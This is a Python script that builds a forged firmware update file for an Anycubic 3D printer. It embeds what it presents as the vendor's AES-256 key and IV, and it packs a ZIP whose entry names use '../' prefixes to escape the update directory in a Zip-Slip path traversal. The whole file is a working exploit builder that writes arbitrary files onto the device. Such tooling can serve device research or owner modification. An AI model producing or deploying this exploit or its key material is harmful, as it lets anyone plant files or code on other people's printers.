#!/usr/bin/env python3
"""Build an Anycubic K2Pro Spe A update.bin containing a Zip-Slip payload.

Layout: 32-byte header + AES-256-CBC body.
Header: magic 14 17 0b 17, version 3.1.5, model 0, size LE32, MD5(body).
Body: encrypted ZIP; ZIP entry names may use ../ to escape /mnt/UDISK.
Usage: ./build_update_bin.py <payload_dir> <out_update.bin>
"""
import hashlib, os, struct, subprocess, sys, tempfile, zipfile

KEY = "78B6A614B6B6E361DC84D705B7FDDA33C967DDF2970A689F8156F78EFE0B1FCE"
IV  = "54E37626B9A699403064111F77858049"

def main(payload, out, prefix="../../"):
    with tempfile.TemporaryDirectory() as td:
        inner = os.path.join(td, "inner.zip")
        with zipfile.ZipFile(inner, "w", zipfile.ZIP_STORED) as z:
            for dp, _, fns in os.walk(payload):
                for fn in fns:
                    p = os.path.join(dp, fn)
                    rel = os.path.relpath(p, payload)
                    z.writestr(prefix + rel.replace(os.sep, "/"), open(p, "rb").read())
        raw = open(inner, "rb").read()
        raw += b"\x00" * ((-len(raw)) % 16)
        body = os.path.join(td, "body.enc")
        subprocess.run(["openssl", "enc", "-aes-256-cbc", "-nopad",
            "-K", KEY, "-iv", IV, "-in", "/dev/stdin", "-out", body],
            input=raw, check=True)
        body_b = open(body, "rb").read()
        hdr = bytearray(32)
        hdr[0:4] = bytes.fromhex("14170b17")
        hdr[4:7] = bytes((3, 1, 5))
        hdr[12:16] = struct.pack("<I", len(body_b))
        hdr[16:32] = hashlib.md5(body_b).digest()
        open(out, "wb").write(hdr + body_b)
        print("wrote", out, len(hdr) + len(body_b), "bytes")

if __name__ == "__main__":
    if len(sys.argv) not in (3, 4):
        sys.exit("usage: build_update_bin.py <payload_dir> <out_update.bin> [zip_prefix]")
    main(sys.argv[1], sys.argv[2], sys.argv[3] if len(sys.argv) == 4 else "../../")
